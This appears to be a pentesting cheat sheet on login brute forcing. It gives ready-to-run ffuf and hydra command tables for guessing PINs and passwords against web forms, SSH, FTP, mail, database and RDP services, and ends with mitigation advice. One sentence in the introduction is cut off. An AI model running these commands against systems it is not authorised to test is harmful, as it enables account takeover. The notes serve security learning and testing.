### What is It:
Login brute forcing is an attack technique that involves guessing every possible credential combination until the correct one is discovered. Realistically attackers rarely use true brute forcing as it requires super or quantum computers to practically try every combination within a reasonable amount of time. There are several types of brute
### How to Find It
You don't really have to find this one. Just locate a login page or some kind of authentication portal and you have your interface. 
### How to Exploit it:
There are many ways to exploit broken authentication and login interfaces. The best ones are below and they include standard username and password brute forces, OTP brute forces, and PIN brute forces.
#### PIN Brute Forcing:

| Command                                                      | Purpose                                                |
| ------------------------------------------------------------ | ------------------------------------------------------ |
| `seq -w 0 9999 > pins.txt`                                   | Create PIN combinations from 0-9999                    |
| `ffuf -w pins.txt:FUZZ -u "http://IP:PORT/pin?pin=FUZZ" -ac` | Fuzzes the PIN combinations until a valid one is found |

#### Dictionary Attack

| Command                                                                                                                                                                            | Purpose                                           |
| ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------- |
| `ffuf -w /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt:FUZZ -u "http://IP:PORT/" -X POST -d "password=FUZZ" -H "Content-Type: application/x-www-form-urlencoded" -ac` | Fuzzes the password field in an HTTP POST request |

#### Hydra

| Command                                                                                                                                            | Purpose               |
| -------------------------------------------------------------------------------------------------------------------------------------------------- | --------------------- |
| `hydra -L /path/to/username_list.txt -P /path/to/password_list.txt ftp://IP`                                                                       | FTP                   |
| `hydra -L /path/to/username_list.txt -P /path/to/password_list.txt ssh://IP`                                                                       | SSH                   |
| `hydra -L /path/to/username_list.txt -P /path/to/password_list.txt http://IP http-post-form "/form.php:user=^USER^&pass=^PASS^:F=FAILURE_MESSAGE"` | HTTP POST             |
| `hydra -L /path/to/username_list.txt -P passwords.txt http://IP http-get /endpoint`                                                                | HTTP GET              |
| `hydra -L /path/to/username_list.txt -P /path/to/password_list.txt smtp://DOMAIN`                                                                  | SMTP                  |
| `hydra -L /path/to/username_list.txt -P /path/to/password_list.txt pop3://DOMAIN`                                                                  | POP3                  |
| `hydra -L /path/to/username_list.txt -P /path/to/password_list.txt imap://DOMAIN`                                                                  | IMAP                  |
| `hydra -L /path/to/username_list.txt -P /path/to/password_list.txt mysql://IP`                                                                     | MySQL                 |
| `hydra -L /path/to/username_list.txt -P /path/to/password_list.txt mssql://IP`                                                                     | MSSQL                 |
| `hydra -P /path/to/password_list.txt vnc://IP`                                                                                                     | VNC                   |
| `hydra -l /path/to/username_list.txt -P /path/to/password_list.txt rdp://IP`                                                                       | RDP                   |
| `-s`                                                                                                                                               | PORT                  |
| `-M`                                                                                                                                               | File with server list |
| `-l`                                                                                                                                               | Single username entry |
| `-p`                                                                                                                                               | Single password entry |
| `F=`                                                                                                                                               | Failure response      |
| `S=`                                                                                                                                               | Success Response      |
I didn't cover Medusa because it's essentially a more clunky clone of Hydra, which makes it redundant.
### How to Prevent It:
There are several ways an organization can mitigate credential brute forcing attacks:
1. Implement strict account lockout policies - set a limit of five failed login attempts before a timeout or a lockout to prevent automated brute forcing
2. Implement rate limits to avoid letting servers get overloaded with authentication requests
3. Enforce strict password complexity and strength policies to ensure passwords can't be guessed easily
4. Rotate passwords frequently to avoid unauthorized access from leaks
5. Disable or change default credentials on platforms
6. Implement Multi-Factor Authentication (MFA) so successful brute forces are blocked by a second layer of authentication